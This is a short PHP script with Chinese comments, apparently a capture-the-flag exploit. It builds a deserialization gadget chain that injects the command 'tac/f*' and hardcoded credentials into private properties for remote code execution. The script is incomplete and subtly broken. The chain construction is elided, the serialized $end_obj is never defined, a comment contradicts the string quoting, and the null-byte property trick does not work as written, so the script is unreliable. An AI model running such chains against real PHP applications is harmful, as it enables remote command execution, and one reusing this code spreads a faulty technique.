<?php

// 1. 完整的类定义 (必须在本地定义，否则无法序列化私有属性)
class bits{
    private $cmd;
    private $username;
    private $password;
    public function __invoke(){}
}

class CTF{
    public $func;
    public function __set($a, $b){}
    public function unser(){}
}

class anything{
    public $var1 = "aaa";
    public $var2;
    public function __toString(){}
}

class endpoint{
    public $bits2ctf;
    public function __destruct(){}
}

// --- 构造攻击链 ---
// 1. bits 对象 (RCE 核心)
$bit_obj = new bits();

// ✅ 正确的方法：使用变量存储带空字节的属性名
// 在单引号字符串中，你需要使用转义字符 '\0' 来表示空字节。

$cmd_prop = "\0bits\0cmd";
$user_prop = "\0bits\0username";
$pass_prop = "\0bits\0password";

// 通过变量赋值来设置私有属性
$bit_obj->$cmd_prop = 'tac/f*'; 
$bit_obj->$user_prop = '1diot9'; 
$bit_obj->$pass_prop = 'BITs2CTF'; 

// ... 后续构造和序列化 ...

$payload = serialize($end_obj);
echo $payload;
?>